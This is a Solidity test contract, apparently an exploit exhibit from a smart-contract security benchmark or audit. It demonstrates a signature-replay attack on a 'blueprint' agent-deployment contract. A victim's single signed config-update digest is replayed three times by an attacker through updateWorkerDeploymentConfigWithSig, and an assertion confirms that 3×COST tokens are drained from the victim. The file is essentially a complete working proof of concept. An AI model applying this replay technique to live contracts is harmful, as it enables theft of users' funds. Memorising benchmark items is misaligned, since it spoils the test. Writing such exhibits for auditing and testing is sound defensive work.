// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_102_L07_r1 is ExhibitHarness {
    address private victim;
    address private attacker;
    address private worker;
    bytes32 private projId;
    bytes32 private reqId;
    uint256 private constant VICTIM_PK = 0xB0B;
    uint256 private constant COST = 100e18;
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER = "serverURL";
    string private constant UPDATED = "updatedConfig";

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = vm.addr(0xA77AC);
        worker = vm.addr(0x1234);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupProtocol();
        _setupVictimAndProject();
        _attack();
    }

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _setupVictimAndProject() private {
        mockToken.mint(victim, 10000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        projId = keccak256("proj1");
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(projId, PROPOSAL, address(0), SERVER, address(mockToken));

        vm.prank(worker);
        blueprint.submitDeploymentRequest(projId, reqId);
    }

    function _attack() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, UPDATED, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 balBefore = mockToken.balanceOf(victim);
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 3; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), projId, reqId, UPDATED, sig
            );
        }
        vm.stopPrank();
        uint256 balAfter = mockToken.balanceOf(victim);

        assertEq(balBefore - balAfter, 3 * COST, "replay did not drain victim");
    }
}
